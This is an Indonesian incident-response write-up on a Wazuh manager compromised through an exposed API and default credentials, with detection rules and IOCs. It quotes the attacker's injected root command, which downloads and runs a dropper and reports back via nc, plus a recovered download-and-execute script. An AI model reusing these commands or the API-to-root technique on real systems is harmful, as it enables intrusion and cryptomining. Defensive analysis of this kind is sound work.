---
layout: post
title: "Ketika SIEM Jadi Pintu Masuk: Wazuh API, Password Default, dan Root Shell"
category: cybersecurity
tags: [cybersecurity, wazuh, blue team, incident response, cryptominer, SIEM]
fullview: false
description: Insiden Wazuh manager yang disusupi berulang kali lewat API yang terbuka ke internet dan kredensial default. Tanpa exploit CVE, tetap berakhir dengan root shell, crypto miner, dan percobaan remote access.
---

# Ketika SIEM Jadi Pintu Masuk: Wazuh API, Password Default, dan Root Shell

TLP:CLEAR · Incident response, Desember 2026 · IOC dan detection rule ada di akhir tulisan

---

## TL;DR

- Laporan awalnya cuma "Wazuh down" dan `wazuh-analysisd` segfault. Ternyata **server Wazuh manager-nya sudah disusupi sekitar 12 jam**. Setelah log API sejak Maret ditelusuri, ternyata **ini intrusi ke-6**: penyerang pertama kali masuk 25 Oktober 2026, dua bulan sebelumnya.
- Penyerang masuk lewat **Wazuh API (55000/tcp) yang terbuka ke internet**, lalu login dengan **kredensial default** `wazuh:wazuh`. Login sukses di percobaan pertama, tanpa brute force.
- Lewat API, penyerang menyisipkan blok `<localfile>` bertipe `command` ke `ossec.conf`, lalu me-restart manager. `wazuh-logcollector` menjalankan perintah itu **sebagai root setiap 10 detik**. Akses API sama dengan root shell.
- Yang terpasang: XMRig (CPU ~600%), dropper MeshAgent, beacon C2 lewat cron, tool "lc2 runner" yang dikendalikan lewat Cloudflare Tunnel. Cron sistem juga dihapus.
- Penyerang mencoba menyebar ke **semua agent** lewat `agent.conf` grup default. Gagal, karena agent memakai default `logcollector.remote_commands=0`.
- **Vektornya bukan exploit CVE**, tapi salah konfigurasi. Meski begitu, versi 4.14.3 yang dipakai **masih terdampak beberapa CVE Wazuh 2026** yang patch-nya baru keluar di 4.14.7–4.14.10. Jadi tetap wajib upgrade.

---

## Awalnya cuma "Wazuh down"

Wazuh dilaporkan tidak stabil dan `wazuh-analysisd` sempat segfault. Biasanya ini masalah resource: indexer penuh, queue numpuk, atau RAM habis. Begitu login ke server, load average-nya sekitar 6,8 dan satu proses memakan hampir enam core:

```text
PID    USER  %CPU  COMMAND
17810  root  598   /var/tmp/.usr_1u69/d1u69/b1u69 ...
```

Proses berjalan sebagai root, binary-nya ada di folder tersembunyi di `/var/tmp`, dan cwd-nya `/var/ossec`. Dari tiga petunjuk ini kelihatan bahwa yang menjalankan miner itu adalah proses Wazuh sendiri.

---

## Infection chain

```text
Scanner internet
   │  GET /openapi.json            (tanpa auth, memastikan target adalah Wazuh API)
   ▼
POST /security/user/authenticate   wazuh:wazuh  → 200 OK (percobaan pertama)
   │
   ├─ GET  /manager/configuration
   ├─ PUT  /manager/configuration  → sisipkan <localfile> command
   ├─ PUT  /manager/restart
   └─ PUT  /groups/default/configuration → agent.conf ke semua agent
   ▼
wazuh-logcollector (root) menjalankan perintah tiap 10 detik
   ▼
dropper MeshAgent · XMRig · beacon cron · lc2 runner · hapus cron sistem
```

Semua langkah di atas tercatat rapi di `/var/ossec/logs/api.log`. Waktunya dalam WIB:

| Waktu | Kejadian |
|---|---|
| 06:27 | `/openapi.json`, lalu login API sukses sebagai `wazuh` |
| 06:39 | `GET` lalu `PUT /manager/configuration`, lalu `PUT /manager/restart` |
| 06:40 | `PUT /groups/default/configuration`, uji eksekusi di agent (`WAZUH_A_EXEC_PROOF_*`) |
| 06:40 | Miner `b1u69` mulai jalan |
| 06:41 | Cron sistem dihapus, cron root beacon dipasang |
| 07:12 | Komponen kedua: lc2 runner dengan controller di `trycloudflare.com` |
| 07:47 | Login API dari IP lain |
| 12:35 | `wazuh-analysisd` segfault (gejala yang dilaporkan) |
| 16:40 | Penyerang kembali, `PUT` konfigurasi dan restart 2×, refresh persistence |

Penyerang kembali setidaknya tiga kali dari empat IP berbeda. Tiga di antaranya satu blok di provider VPN/hosting yang sama.

---

## Teknik utamanya: `<localfile>` command

Fitur ini resmi dan sudah lama ada. Wazuh bisa menjalankan perintah secara berkala dan memonitor outputnya, misalnya `df -P` atau `netstat`. Di manager, perintah ini dijalankan oleh `wazuh-logcollector` **sebagai root**.

Blok yang disisipkan penyerang ke `ossec.conf` (ID instalasi MeshAgent disensor):

```xml
<localfile>
  <log_format>command</log_format>
  <command>if ! pgrep -x wazuhplugin >/dev/null; then
    curl -k -o /tmp/wazuhplugin "https://132.243.168.125/agent_endpoint_meshagents?id=<redacted>&installflags=2&meshinstall=6" ||
    wget --no-check-certificate -O /tmp/wazuhplugin "https://132.243.168.125/agent_endpoint_meshagents?id=<redacted>&installflags=2&meshinstall=6" &&
    chmod +x /tmp/wazuhplugin && /tmp/wazuhplugin -install && rm -f /tmp/wazuhplugin*; fi;
    st=$?; if [ $st -eq 0 ]; then echo "OK" | nc -w 5 178.162.242.132 14442;
    else echo "NOT OK" | nc -w 5 178.162.242.132 14442; fi</command>
  <frequency>10</frequency>
</localfile>
```

Ada beberapa hal menarik dari blok ini:

1. **Self-healing.** Perintah ini jalan tiap 10 detik dan selalu mengecek `pgrep -x wazuhplugin`. Kalau proses MeshAgent di-kill, ia akan dipasang ulang. Membunuh proses saja tidak cukup; konfigurasinya juga harus dibersihkan.
2. **Status dilaporkan ke penyerang.** Hasil instalasi (`OK` atau `NOT OK`) dikirim lewat `nc` ke port 14442.
3. **Menyamar.** Nama file `wazuhplugin` dibuat supaya terlihat wajar di server Wazuh.
4. **Menghapus jalur alert.** Blok ini **menggantikan** blok integrasi Telegram yang sebelumnya ada di `ossec.conf`. Alert ke tim pun ikut terputus, entah disengaja atau tidak.

MeshAgent-nya sendiri ternyata **belum pernah berhasil terpasang**. Yang berhasil jalan justru payload lain yang dipasang lewat jalur yang sama.

---

## Artefak yang ditemukan

| Komponen | Lokasi / detail |
|---|---|
| XMRig | `/var/tmp/.usr_1u69/d1u69/b1u69`, pool `auto.c3pool.org:443` dan `pool.supportxmr.com:80` |
| Dropper MeshAgent | `/tmp/wazuhplugin`, unduhan berulang (2 varian hash) |
| Beacon C2 | `/var/spool/cron/root` → `6,49 * * * * /var/tmp/.beacon_5df9.sh`, salinan kedua `.beacon_3bda.sh` |
| lc2 runner | `/root/.cache/.lc2_*/linux-scanner-runner-amd64`, controller di `*.trycloudflare.com` |
| Persistence tersembunyi | `/usr_1u69`, `/.cache`, `/.config/.local/.svc`, `/usr/lib/systemd/cache/{asset-indexer,health-monitor}`, `/dev/shm/.khp`, `/etc/.dd`, beberapa file `.shim*` di `/tmp` |
| Sabotase | Cron sistem (logrotate, sysstat, 0hourly, 0anacron, dll.) dihapus, mode `/usr/bin/crontab` diubah dari 4755 ke 0755 |
| Agent palsu | Dua agent baru bernama `poc-<hex>` terdaftar ke manager |

Persistence-nya **berlapis**. Pembersihan pertama berhasil mematikan semua proses, tapi sweep kedua masih menemukan 17 path lagi: salinan miner di home root, beacon kedua, dan folder di `/usr/lib/systemd/cache`. Total ada 41 path yang dikarantina.

`rpm -Va` tidak menemukan binary sistem yang dimodifikasi. Tidak ada `ld.so.preload`, tidak ada SSH key atau user baru. Jadi tidak ada rootkit di level userland; yang ada hanya persistence lewat cron, folder tersembunyi, dan konfigurasi Wazuh.

---

## Bagian yang menyelamatkan: `remote_commands=0`

Bagian ini yang paling penting buat yang mengelola banyak agent.

Penyerang tidak berhenti di manager. Lewat `PUT /groups/default/configuration`, ia mengubah `agent.conf` yang otomatis didistribusikan ke **semua agent** di grup default. Isinya dimulai dengan uji eksekusi:

```text
WAZUH_A_EXEC_PROOF_3588bd346c58
```

Agent memang **menerima** konfigurasi itu. Log agent menunjukkan loop reload mulai pukul 06:40:

```text
2026/12/30 06:40:16 wazuh-agentd: INFO: Agent is reloading due to shared configuration changes.
2026/12/30 06:40:25 wazuh-agentd: INFO: Buffer agent.conf updated, enable: 1 size: 5000
...
```

Tapi perintahnya **tidak pernah dieksekusi**, karena di agent berlaku nilai default ini:

```text
logcollector.remote_commands=0
wazuh_command.remote_commands=0
```

Dengan nilai ini, agent mengabaikan `<localfile>` bertipe command yang datang dari `agent.conf` manager. Sweep IOC di beberapa agent (proses, cron, file, koneksi keluar) semuanya bersih.

Seandainya ada yang pernah mengubah nilai ini menjadi `1` supaya bisa push command dari manager, insiden ini akan langsung menjadi kompromi di semua server.

---

## Apakah ada CVE?

Pertanyaan ini perlu dijawab dalam dua bagian.

**Apakah serangannya memakai exploit CVE? Tidak.** Di `api.log`, semua sesi penyerang diawali `POST /security/user/authenticate` dengan user `wazuh` yang langsung mendapat `200`, lalu memakai endpoint resmi (`PUT /manager/configuration`, `PUT /manager/restart`). Tidak ada request aneh, payload deserialisasi, atau path traversal. CVE-2025-24016 yang terkenal (RCE DistributedAPI, CVSS 9.9) juga hanya berdampak ke versi 4.4.0–4.9.0.

**Apakah versi 4.14.3 bebas CVE? Juga tidak.** Sepanjang 2026, Wazuh menerbitkan cukup banyak advisory, dan banyak patch-nya baru keluar di 4.14.7 sampai 4.14.10. Beberapa yang relevan:

| Advisory | Ringkasan | Fix | Berlaku di server ini? |
|---|---|---|---|
| CVE-2026-74040 / GHSA-88p6-7cm8-xwj8 (Critical 9.1) | Worker cluster bisa menimpa `ossec.conf` di master, berujung root RCE | 4.14.8 | Tidak bisa dieksploitasi: cluster dinonaktifkan |
| GHSA-prv5-356m-qgq3 (High 7.4) | File write tanpa auth lewat hostname syslog di analysisd | 4.14.10 | Tidak: syslog hanya dari FortiGate dan tidak ada rule `check_diff` custom |
| GHSA-27gv-q7q6-f5qh (High) | Bypass password kosong di `security.update_user`, mengambil alih akun `wazuh` | lihat advisory | Perlu patch |
| GHSA-3xm6-wp5v-2fm9 (High) | `check_token` tidak membatalkan token admin yang sudah dicabut | lihat advisory | Perlu patch (relevan saat mencabut token penyerang) |
| GHSA-56q3-6xp9-9xh9 (High) | Request body tanpa batas membuat `wazuh-apid` mati tanpa auth | lihat advisory | Perlu patch |

Daftar lengkapnya ada di [halaman security advisory Wazuh](https://github.com/wazuh/wazuh/security/advisories). Kesimpulannya: penyerang **tidak butuh** CVE karena pintunya memang terbuka dengan kunci bawaan. Setelah pintunya ditutup, server tetap harus di-upgrade minimal ke **4.14.10**.

---

## Kenapa Wazuh sendiri tidak teriak?

Wazuh sebenarnya mencatat cukup banyak:

- Request API ada di `api.log`.
- Perubahan crontab root memicu rule **2833**, tapi levelnya cuma **8**. Integrasi notifikasi dipasang di level 12, jadi alert ini tidak terkirim.
- Rule bawaan untuk "API diakses dari IP luar" atau "konfigurasi manager diubah lewat API" tidak ada.
- `/tmp` di host ini adalah **tmpfs**, jadi FIM realtime tidak menghasilkan event dari sana.

Masalahnya bukan data yang kurang, tapi **tidak ada yang menganggap aktivitas di SIEM itu sendiri sebagai sesuatu yang perlu dimonitor**.

---

## Remediasi yang dilakukan

1. **Containment.** Port 55000 dan 9200 ditutup dari internet (firewalld di host plus FortiGate). Semua token JWT API dicabut.
2. **Eradication.** Proses penyerang di-kill, blok `<localfile>` dihapus dari `ossec.conf`, `agent.conf` dikembalikan ke default, 41 path dikarantina lalu dihapus, agent palsu dihapus, cron root dibersihkan.
3. **Recovery.** Cron sistem dipulihkan, mode `crontab` dikembalikan, integrasi notifikasi dipasang lagi.
4. **Rotasi semua kredensial.** User API, 7 user internal indexer, password `authd` (sekarang wajib), HAProxy stats, dan akun Linux. Token bot notifikasi, private key SSL, dan sertifikat indexer **dianggap bocor**, karena penyerang punya akses root ±12 jam.
5. **Akses dashboard hanya lewat VPN.** Diterapkan dengan ACL HAProxy per segmen VPN.
6. **Deteksi baru.** Rule-nya ada di bawah.

Rekomendasi akhirnya tetap **membangun ulang server**. Setelah root compromise selama setengah hari, "sudah dibersihkan" tidak sama dengan "sudah bisa dipercaya".

### Ternyata bukan yang pertama: enam kali dalam dua bulan

Setelah arsip `api.log` sejak Maret ditelusuri, ternyata penyerang sudah keluar-masuk sejak **25 Oktober 2026**:

| Tanggal | IP | Aktivitas |
|---|---|---|
| 25 Okt | 46.55.225.40 | Login `wazuh`, `PUT /manager/configuration` dan restart 2×, cek `GET /lists/files/zz_pwned`, lalu menghapusnya |
| 6 Nov | 178.162.242.132 | Hanya uji kredensial: `wazuh` dan `wazuh-wui` sukses, `admin` dan `root` gagal |
| 2 Des | 204.12.218.18 | Recon: `/agents`, `syscollector/000/netiface`, `netaddr` |
| 18 Des | 192.42.116.58 | `GET`, lalu `PUT /manager/configuration`, lalu restart |
| 22 Des | 69.30.247.14, 149.36.50.183, 104.244.72.115 | Recon, `PUT` konfigurasi dan restart beberapa kali, `PUT /groups/default/configuration` |
| 23 Des | 149.36.50.179, .182 | Membaca `GET /agents/<id>/config/logcollector/internal` untuk setiap agent |
| 28 Des | 146.70.176.249 | `PUT` konfigurasi, restart, dan `agent.conf` berulang |
| 30 Des | 195.86.24.x, 191.217.223.103 | Insiden yang dibahas di tulisan ini |

Beberapa pola menarik:

- **Uji eksekusi lewat CDB list (25 Okt).** Payload pertama menulis output perintah ke `/var/ossec/etc/lists/zz_pwned`. Penyerang lalu membacanya lewat API (`GET /lists/files/zz_pwned`, dapat `200`), mengganti konfigurasi lagi, dan menghapus file itu. Cara ini memastikan RCE berhasil tanpa butuh koneksi balik.
- **IP callback 30 Des sudah muncul sejak 6 Nov.** `178.162.242.132`, yang menerima laporan `OK`/`NOT OK` dari dropper MeshAgent, ternyata sudah menguji kredensial `wazuh:wazuh` sebulan sebelumnya.
- **Penyerang mengecek apakah agent bisa diperalat (23 Des).** Endpoint `config/logcollector/internal` menampilkan nilai `remote_commands` setiap agent. Setelah itu penyerang tetap mencoba mendorong `agent.conf` (22, 28, dan 30 Des), dan semuanya gagal.

Tidak satu pun dari intrusi ini menghasilkan alert ke tim, karena tidak ada rule yang memonitor API dan semua alert bawaan yang muncul ada di bawah level notifikasi.

Saat menelusuri `/root/.bash_history`, kami juga menemukan potongan skrip lama:

```bash
rm -r config.json
rm -r xmrig
kill -9 xmrig
curl -L -o wazuh http://46.55.225.40:48558/wazuh
wget -O wazuh http://46.55.225.40:48558/wazuh
chmod +x wazuh && chmod 777 wazuh && ./wazuh
```

IP-nya sama dengan penyerang 25 Oktober. Skrip ini membunuh miner pesaing (`xmrig`), lalu mengunduh binary yang diberi nama `wazuh` supaya tidak mencolok. File binary-nya sudah tidak ada saat diperiksa.

Karena penyerang berkali-kali punya akses root, kami juga menjalankan sweep yang tidak bergantung pada IOC yang sudah dikenal:

- `rpm -V` untuk paket Wazuh, indexer, dashboard, dan filebeat;
- file ELF yang tidak tercatat di paket mana pun di direktori rawan;
- unit systemd, SUID, dan kernel module yang tidak tercatat di paket;
- `ld.so.preload`, profile script, `authorized_keys`, dan sudoers;
- proses yang binary-nya sudah dihapus;
- file `.pth` di Python framework Wazuh.

Hasilnya bersih. Tapi "tidak ketemu" tetap berbeda dengan "pasti tidak ada", apalagi isi payload 25 Oktober, 18 Desember, dan 22 Desember tidak bisa direkonstruksi lagi.

---

## Pelajaran

1. **Ganti password default segera setelah instalasi.** Pakai `wazuh-passwords-tool.sh` untuk semua user API dan indexer. Kredensial default `wazuh:wazuh` dan `wazuh-wui:wazuh-wui` itu publik.
2. **Jangan expose port admin ke internet.** 55000 (API) dan 9200 (indexer) cukup diakses dari jaringan internal. Yang perlu publik hanya 1514/1515 untuk agent, itu pun sebaiknya dibatasi.
3. **Batasi role API.** Integrasi yang cuma butuh membaca data sebaiknya pakai user read-only, bukan akun administrator.
4. **Jangan pernah aktifkan `remote_commands=1` di agent** kecuali benar-benar paham risikonya.
5. **Monitor SIEM-mu sendiri.** Alert untuk akses API dari IP non-internal, perubahan konfigurasi via API, perubahan `ossec.conf` dan cron, serta eksekusi dari `/tmp`.
6. **Pakai password berbeda di tiap server.** Kalau satu server jebol, server lain tidak ikut terbuka.
7. **Tetap upgrade.** Konfigurasi yang benar tidak menggantikan patch. Untuk 4.14.x, minimal 4.14.10.
8. **Telusuri log ke belakang.** Insiden yang terlihat hari ini bisa jadi bukan yang pertama. Di kasus ini, intrusi pertama terjadi dua bulan sebelum ada yang sadar.

---

## Detection rule

### Wazuh rules

Buat list `etc/lists/internal-networks` (isi dengan prefix jaringan internal dan VPN kamu, format `192.168.1.:`), daftarkan di `<ruleset>` dengan `<list>etc/lists/internal-networks</list>`, lalu tambahkan rule berikut. Supaya rule API bisa jalan, `api.log` juga perlu dibaca sebagai localfile:

```xml
<localfile>
  <log_format>syslog</log_format>
  <location>/var/ossec/logs/api.log</location>
</localfile>
```

```xml
<group name="wazuh_api,">
  <!-- Perubahan konfigurasi / restart lewat API -->
  <rule id="100960" level="12">
    <if_sid>400</if_sid>
    <field name="method" type="pcre2">^(PUT|POST|DELETE)$</field>
    <field name="uri" type="pcre2">^/(manager|cluster)/(configuration|restart|files)|^/cluster/[^/]+/(configuration|restart)|^/groups/[^/]+/(configuration|files)|^/security/(users|roles|policies|rules|config)|^/active-response|^/agents/(upgrade|restart)</field>
    <description>Wazuh API: perubahan konfigurasi/restart via API ($(method) $(uri)) dari $(srcip)</description>
    <mitre><id>T1562.001</id></mitre>
  </rule>

  <!-- API diakses dari luar jaringan internal -->
  <rule id="100961" level="12">
    <if_sid>400</if_sid>
    <list field="srcip" lookup="not_address_match_key">etc/lists/internal-networks</list>
    <description>Wazuh API diakses dari IP non-internal $(srcip) ($(method) $(uri))</description>
    <mitre><id>T1133</id></mitre>
  </rule>

  <!-- Brute force login API -->
  <rule id="100962" level="12" frequency="6" timeframe="120">
    <if_matched_sid>411</if_matched_sid>
    <same_srcip />
    <description>Wazuh API: banyak login gagal (401) dari $(srcip)</description>
    <mitre><id>T1110</id></mitre>
  </rule>
</group>

<group name="syscheck,">
  <rule id="100965" level="12">
    <if_sid>550,553,554</if_sid>
    <field name="file" type="pcre2">^/var/ossec/etc/(ossec\.conf|local_internal_options\.conf|shared/[^/]+/agent\.conf|rules/|decoders/)</field>
    <description>FIM: konfigurasi Wazuh berubah - $(file)</description>
    <mitre><id>T1562.001</id></mitre>
  </rule>

  <rule id="100966" level="12">
    <if_sid>550,553,554</if_sid>
    <field name="file" type="pcre2">^(/var/spool/cron/|/etc/cron(tab$|\.d/|\.daily/|\.hourly/|\.weekly/|\.monthly/))</field>
    <description>FIM: file cron berubah - $(file)</description>
    <mitre><id>T1053.003</id></mitre>
  </rule>
</group>

<group name="audit,">
  <rule id="100968" level="12">
    <if_sid>80700</if_sid>
    <field name="audit.key">^susp_exec$</field>
    <description>Auditd: eksekusi program dari direktori temp ($(audit.exe))</description>
    <mitre><id>T1059.004</id></mitre>
  </rule>
</group>

<!-- Naikkan perubahan crontab root dari level 8 ke 12 -->
<group name="syslog,cron,">
  <rule id="2833" level="12" overwrite="yes">
    <if_sid>2832</if_sid>
    <match>REPLACE (root)</match>
    <description>Root's crontab entry changed.</description>
    <mitre><id>T1053.003</id></mitre>
  </rule>
</group>
```

Satu catatan dari pengalaman memasang rule FIM ini: field `perm_after` dan regex ke `full_log` tidak bisa diandalkan untuk event syscheck. Yang konsisten adalah `<field name="file" type="pcre2">`.

### Auditd

`/tmp` yang berupa tmpfs tidak tertangkap FIM realtime, jadi eksekusinya ditangkap lewat auditd:

```text
-w /tmp/ -p x -k susp_exec
-w /var/tmp/ -p x -k susp_exec
-w /dev/shm/ -p x -k susp_exec
-w /var/ossec/etc/ossec.conf -p wa -k wazuh_conf
-w /var/spool/cron/ -p wa -k cron_mod
```

### Hunting cepat di Wazuh manager

```bash
# Ada localfile command selain bawaan?
grep -B1 -A3 '<log_format>command' /var/ossec/etc/ossec.conf

# agent.conf grup berisi sesuatu yang aneh?
cat /var/ossec/etc/shared/*/agent.conf

# Siapa saja yang SUKSES login ke API, dan dari mana? (termasuk arsip lama)
zcat -f /var/ossec/logs/api/*/*/* /var/ossec/logs/api.log 2>/dev/null \
  | sed -E 's/ \([0-9a-f]{32}\)//' \
  | grep 'POST /security/user/authenticate' | grep -E ': 200$' \
  | awk '{print $4, $5}' | sort | uniq -c | sort -rn

# Perubahan konfigurasi lewat API (termasuk arsip lama)
zcat -f /var/ossec/logs/api/*/*/* /var/ossec/logs/api.log 2>/dev/null \
  | grep -E '"PUT /(manager|groups/[^/]+)/configuration|"PUT /manager/restart|"(GET|DELETE) /lists/files/'

# Nilai remote_commands di agent
grep -r remote_commands /var/ossec/etc/local_internal_options.conf /var/ossec/etc/internal_options.conf
```

---

## IOC

### IP yang login ke Wazuh API dengan kredensial default

```text
46.55.225.40        25 Okt  (PUT config, zz_pwned)
178.162.242.132     6 Nov   (uji kredensial; juga callback 30 Des)
204.12.218.18       2 Des   (recon)
192.42.116.58       18 Des  (PUT config)
5.172.188.87        18 Des
69.30.247.14        22 Des  (recon)
149.36.50.183       22 Des  (PUT config, agent.conf)
109.196.154.206     22 Des
104.244.72.115      22 Des  (PUT config)
149.36.50.179       23 Des  (recon agent)
149.36.50.182       23 Des  (recon logcollector agent)
146.70.176.249      28 Des  (PUT config, agent.conf)
195.86.24.133       30 Des
195.86.24.134       30 Des
195.86.24.136       30 Des
191.217.223.103     30 Des
```

### Infrastruktur

```text
132.243.168.125          MeshAgent download (agent_endpoint_meshagents)
178.162.242.132:14442    callback status instalasi (nc)
45.32.185.122:3333       mining pool
196.217.111.36:443       beacon C2
46.55.225.40:48558       download "wazuh" (insiden sebelumnya)
```

### Domain

```text
path1.redirectmeplease.online
cheers-elderly-typical-lou.trycloudflare.com
auto.c3pool.org
pool.supportxmr.com
```

### Wallet XMR

```text
8BC6KTDbqHfikWeyHpvJRNTbczAWLgf1kUd9mFXn7A5nad2iEgTfen5DdNdG7K5zDgiAfrWzkCNjUF3Wo5odURQHCvmfRhA
```

### SHA-256

```text
b20f39fc00d242e706b6c30367ad811c676e0575050a4ec2f30104b696944b49  b1u69 (XMRig)
bf59837a9b242157f13e3f09530205c1f4c33694a37af4868f8a3bcc86248aee  wazuhplugin (MeshAgent dropper)
0c2f04f84bcb096e0a3a3c673aa152e224a8c7b11d0f7123a7dedb9fcbc3736e  wazuhplugin (varian kedua)
18757845b14651b7425a49f57b1f25b5891583dd929f0c834bc6c7f171abbac5  linux-scanner-runner-amd64 (lc2)
3dcceca29beea67937423b8966676597489f04034865214bad73b474ee7902e4  .beacon_3bda.sh
165b3c14329cb0763431bdcfc053a9e14055f1e6e265b4883c64e85995e48052  .shimA
28c732bb091dc43bfa4e886109dea8f5fa29cda5a4989e2db75ffeb854a1075f  .shimB
```

### Path dan string

```text
/var/tmp/.usr_1u69/
/usr_1u69/
/root/.usr_1u69/
/root/.cache/.lc2_*/
/root/.cache/.amq_*/
/usr/lib/systemd/cache/asset-indexer
/usr/lib/systemd/cache/health-monitor
/var/tmp/.beacon_*.sh
/var/tmp/.beacon-endpoint
/tmp/wazuhplugin
/dev/shm/.khp
WAZUH_A_EXEC_PROOF_
/var/ossec/etc/lists/zz_pwned
agent name: poc-<8 hex>
```

---

Kalau kamu mengelola Wazuh, coba cek tiga hal ini sekarang juga: apakah port 55000 bisa dijangkau dari luar, apakah `wazuh:wazuh` masih bisa login, dan apa isi `<localfile>` di `ossec.conf`-mu. Ketiganya bisa dicek dalam lima menit.
